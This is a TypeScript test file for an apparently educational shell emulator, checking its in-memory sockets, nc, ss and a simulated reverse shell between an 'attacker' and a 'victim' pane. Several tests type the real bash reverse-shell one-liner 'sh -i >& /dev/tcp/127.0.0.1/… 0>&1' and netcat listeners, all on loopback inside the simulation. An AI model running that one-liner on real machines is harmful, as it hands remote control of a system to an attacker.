import { describe, expect, it } from 'vitest'
import { createSockets, tcpTarget } from '../net/socket'
import { boot } from '../testkit'
import { runLine } from './runner'
import type { ShellCtx } from './context'

const tick = () => new Promise((resolve) => setTimeout(resolve, 0))

/** Wait until the table has a listener, so the test does not race the accept. */
async function listening(ctx: ShellCtx, port: number) {
  for (let i = 0; i < 50; i++) {
    if (ctx.rt.net.listening().includes(port)) return
    await tick()
  }
  throw new Error(`nothing listening on ${port}`)
}

describe('the socket table', () => {
  it('refuses a port that is already held', () => {
    const net = createSockets()
    expect(net.listen(7000)).not.toBeNull()
    expect(net.listen(7000)).toBeNull()
    expect(net.listening()).toEqual([7000])
  })

  it('refuses to connect when nothing is listening', () => {
    expect(createSockets().connect(7001)).toBeNull()
  })

  it('moves bytes in one direction', async () => {
    const net = createSockets()
    const listener = net.listen(7002)
    const client = net.connect(7002)
    expect(client).not.toBeNull()
    if (!listener || !client) return

    const accepted = await listener.accept()
    client.write('hello\n')
    expect(await accepted.read()).toBe('hello\n')
    accepted.write('hi back\n')
    expect(await client.read()).toBe('hi back\n')
  })

  it('reads null once the far end has closed', async () => {
    const net = createSockets()
    const listener = net.listen(7003)
    const client = net.connect(7003)
    if (!listener || !client) return
    const accepted = await listener.accept()
    client.close()
    expect(await accepted.read()).toBeNull()
  })

  it('names the socket path, and only that path', () => {
    expect(tcpTarget('/dev/tcp/127.0.0.1/7777')).toEqual({ host: '127.0.0.1', port: 7777 })
    expect(tcpTarget('/dev/tcp/anything/9000')).toEqual({ host: 'anything', port: 9000 })
    expect(tcpTarget('/dev/tcp/127.0.0.1')).toBeNull()
    expect(tcpTarget('/dev/tcp/127.0.0.1/0')).toBeNull()
    expect(tcpTarget('/dev/null')).toBeNull()
  })
})

describe('the reverse shell, across two panes of one page', () => {
  it('refuses when nothing is listening, the way connect(2) does', async () => {
    const { ctx } = boot()
    const out = await runLine('sh -i >& /dev/tcp/127.0.0.1/7777 0>&1', ctx)
    expect(out.code).toBe(1)
    expect(out.stderr).toContain('Connection refused')
  })

  it('needs a socket before 0>&1 means anything', async () => {
    const { ctx } = boot()
    const out = await runLine('sh -i >& /home/ada/out.txt 0>&1', ctx)
    expect(out.code).toBe(1)
    expect(out.stderr).toContain('0>&1 needs fd 1 to be a socket')
  })

  it('needs a connection for -i', async () => {
    const { ctx } = boot()
    const out = await runLine('sh -i', ctx)
    expect(out.code).toBe(1)
    expect(out.stderr).toContain('needs a connection')
  })

  it('hands a working shell to the far end of the connection', async () => {
    const { ctx } = boot()
    // The attacker holds the port; the victim will connect to it.
    const listener = ctx.rt.net.listen(7801)
    expect(listener).not.toBeNull()
    if (!listener) return

    // Pane B types the whole idiom. It returns only when the far end hangs up.
    const victim = runLine('sh -i >& /dev/tcp/127.0.0.1/7801 0>&1', ctx)
    const wire = await listener.accept()

    // The prompt arrives first, like a real shell's.
    expect(await wire.read()).toContain('$ ')

    // And the shell is a real one: it runs what the attacker types.
    wire.write('whoami\n')
    const who = await readUntil(wire, '$ ')
    expect(who).toContain('ada')

    wire.write('echo hello from the far end\n')
    expect(await readUntil(wire, '$ ')).toContain('hello from the far end')

    // A command that fails still answers, and does not end the session.
    wire.write('cat /root/README.md\n')
    expect(await readUntil(wire, '$ ')).toContain('Permission denied')

    wire.write('exit\n')
    expect(await victim).toMatchObject({ code: 0 })
    listener.close()
  })

  it('routes the victim pane\'s own output into the socket, not the pane', async () => {
    const { ctx } = boot()
    const listener = ctx.rt.net.listen(7802)
    if (!listener) return
    const victim = runLine('sh -i >& /dev/tcp/127.0.0.1/7802 0>&1', ctx)
    const wire = await listener.accept()
    await wire.read()
    wire.write('echo quiet\n')
    expect(await readUntil(wire, '$ ')).toContain('quiet')
    wire.write('exit\n')
    const result = await victim
    // Nothing was printed locally: the bytes went over the wire.
    expect(result.stdout).toBe('')
    listener.close()
  })
  it('closes by itself when the far end hangs up', async () => {
    const { ctx } = boot()
    const listener = ctx.rt.net.listen(7803)
    if (!listener) return
    const victim = runLine('sh -i >& /dev/tcp/127.0.0.1/7803 0>&1', ctx)
    const wire = await listener.accept()
    await wire.read()
    wire.write('exit\n')
    expect(await victim).toMatchObject({ code: 0 })
    // The listener saw the logout and came back on its own, without Ctrl-D.
    const held = runLine('nc -l 7804', ctx)
    await listening(ctx, 7804)
    const again = ctx.rt.net.connect(7804)
    expect(again).not.toBeNull()
    again?.write('bye\n')
    again?.close()
    expect((await held).stdout).toContain('bye')
    listener.close()
  })
})
async function readUntil(wire: { read(): Promise<string | null> }, marker: string): Promise<string> {
  let text = ''
  for (let i = 0; i < 20; i++) {
    const chunk = await wire.read()
    if (chunk === null) break
    text += chunk
    if (text.includes(marker)) return text
  }
  return text
}

describe('nc', () => {
  it('holds the port while it waits, and ss can see it', async () => {
    const { ctx } = boot()
    const session = runLine('nc -l 7810', ctx)
    await listening(ctx, 7810)
    const table = (await runLine('ss', ctx)).stdout ?? ''
    expect(table).toContain('127.0.0.1:7810')
    expect(table).toContain('nc')

    // One client, one line, then it closes; the listener ends with the session.
    expect((await runLine('nc 7810 hello', ctx)).code).toBe(0)
    const result = await session
    expect(result.stdout).toContain('Connection from')
    expect(result.stdout).toContain('hello')
  })

  it('refuses a port it cannot bind, and one out of range', async () => {
    const { ctx } = boot()
    const first = runLine('nc -l 7811', ctx)
    await listening(ctx, 7811)
    const twice = await runLine('nc -l 7811', ctx)
    expect(twice.code).toBe(1)
    expect(twice.stderr).toContain('Address already in use')

    const bad = await runLine('nc -l 80', ctx)
    expect(bad.code).toBe(1)
    expect(bad.stderr).toContain('1024..65535')

    // Release the first listener so the test leaves nothing behind.
    ctx.rt.net.connect(7811)?.close()
    await first
  })
})
